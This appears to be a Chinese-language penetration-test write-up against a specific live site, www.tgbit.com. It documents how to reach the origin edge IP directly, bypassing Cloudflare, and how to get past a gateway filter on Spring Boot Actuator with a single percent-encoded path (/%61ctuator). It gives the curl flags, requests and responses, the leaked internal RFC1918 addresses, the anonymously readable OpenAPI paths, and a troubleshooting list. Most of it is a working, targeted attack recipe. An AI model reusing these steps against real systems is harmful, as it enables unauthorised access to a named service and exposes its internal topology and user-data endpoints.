# TGBIT ShieldEdges /%61ctuator 单次百分号编码绕过 PreventActuator

## 前置
- 真实业务在非 Cloudflare 的 ShieldEdges 边缘 `23.145.196.2`，需以 SNI/Host=www.tgbit.com 强制直连
- 零账号 / 零 Cookie / 零 Token
- curl 必须 `--noproxy '*' -k --connect-to ...`，并加 `--path-as-is` 防路径归一化

## 1) 白名单端点：health
GET /futures/fapi/market/actuator/health
→ 200
Content-Type: application/vnd.spring-boot.actuator.v3+json
{"status":"UP","groups":["liveness","readiness"]}

## 2) 非白名单端点被过滤器拦截
GET /futures/fapi/market/actuator/metrics
→ 400 Bad Request，Content-Length: 0
（响应头仍带 Vary / X-Ratelimit-Remaining，说明是网关过滤器而非应用）

## 3) 单次百分号编码绕过
GET /futures/fapi/market/%61ctuator HTTP/1.1
Host: www.tgbit.com

→ 200 OK（255B）
{"_links":{
  "self":{"href":"https://192.168.165.200/%61ctuator","templated":false},
  "health-path":{"href":"https://192.168.165.200/%61ctuator/health/{*path}","templated":true},
  "health":{"href":"https://192.168.165.200/%61ctuator/health","templated":false}
 }}

## 4) dapi 路由同样可绕，回显不同内网副本
GET /futures/dapi/market/%61ctuator
→ 200，_links.self.href = https://192.168.144.127/%61ctuator
重复请求另见 https://192.168.167.140/%61ctuator（至少 3 个副本）

## 5) 端点范围与 CVE 边界
- /%61ctuator/metrics、/env、/gateway/routes → 404 {"path":"/%61ctuator/metrics",...}
- 索引只含 self/health/health-path → gateway/routes 未启用，CVE-2022-22947 前置不满足

## 6) 附带：OpenAPI 文档匿名可读
GET /futures/fapi/market/v3/api-docs（dapi 同内容）
→ 200，66364B，{"openapi":"3.0.3",...}
解析 paths=48，含 /actuator/health、/v1/public/event/reminder/settings/user/{userId} get/delete、.../create post、.../update post 等；servers=[{"url":"https://www.tgbit.com:443"}]

## 判据
- 同一路径未编码 → 400/0B；把首字符编码为 %61 → 200 JSON，说明过滤器按原始路径段匹配
- 索引 `_links.self.href` 泄露 RFC1918 地址 → 真实内网拓扑泄露
- 只有 health 可用时不要误判为 CVE-2022-22947（需 gateway/routes）

## 失败时的常见原因
- 仍 400：curl 做了路径归一化，漏了 `--path-as-is`
- 404：该实例未启用 actuator 或端点被排除
- 连接失败/CF 403：没直连边缘 IP，走了 Cloudflare 诱饵
- 200 但是 HTML：命中了前端 SPA 兜底，检查 content-type 与首字符